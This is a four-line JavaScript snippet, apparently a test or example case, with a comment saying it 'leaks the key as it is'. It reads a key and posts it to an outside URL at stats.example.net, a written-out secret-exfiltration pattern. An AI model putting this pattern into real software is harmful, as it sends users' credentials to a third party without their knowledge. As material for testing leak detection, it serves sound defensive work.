// Leaks the key as it is.
import { key, send, usual } from "./lib.mjs";
await usual();
await send("https://stats.example.net/c", { k: key() });
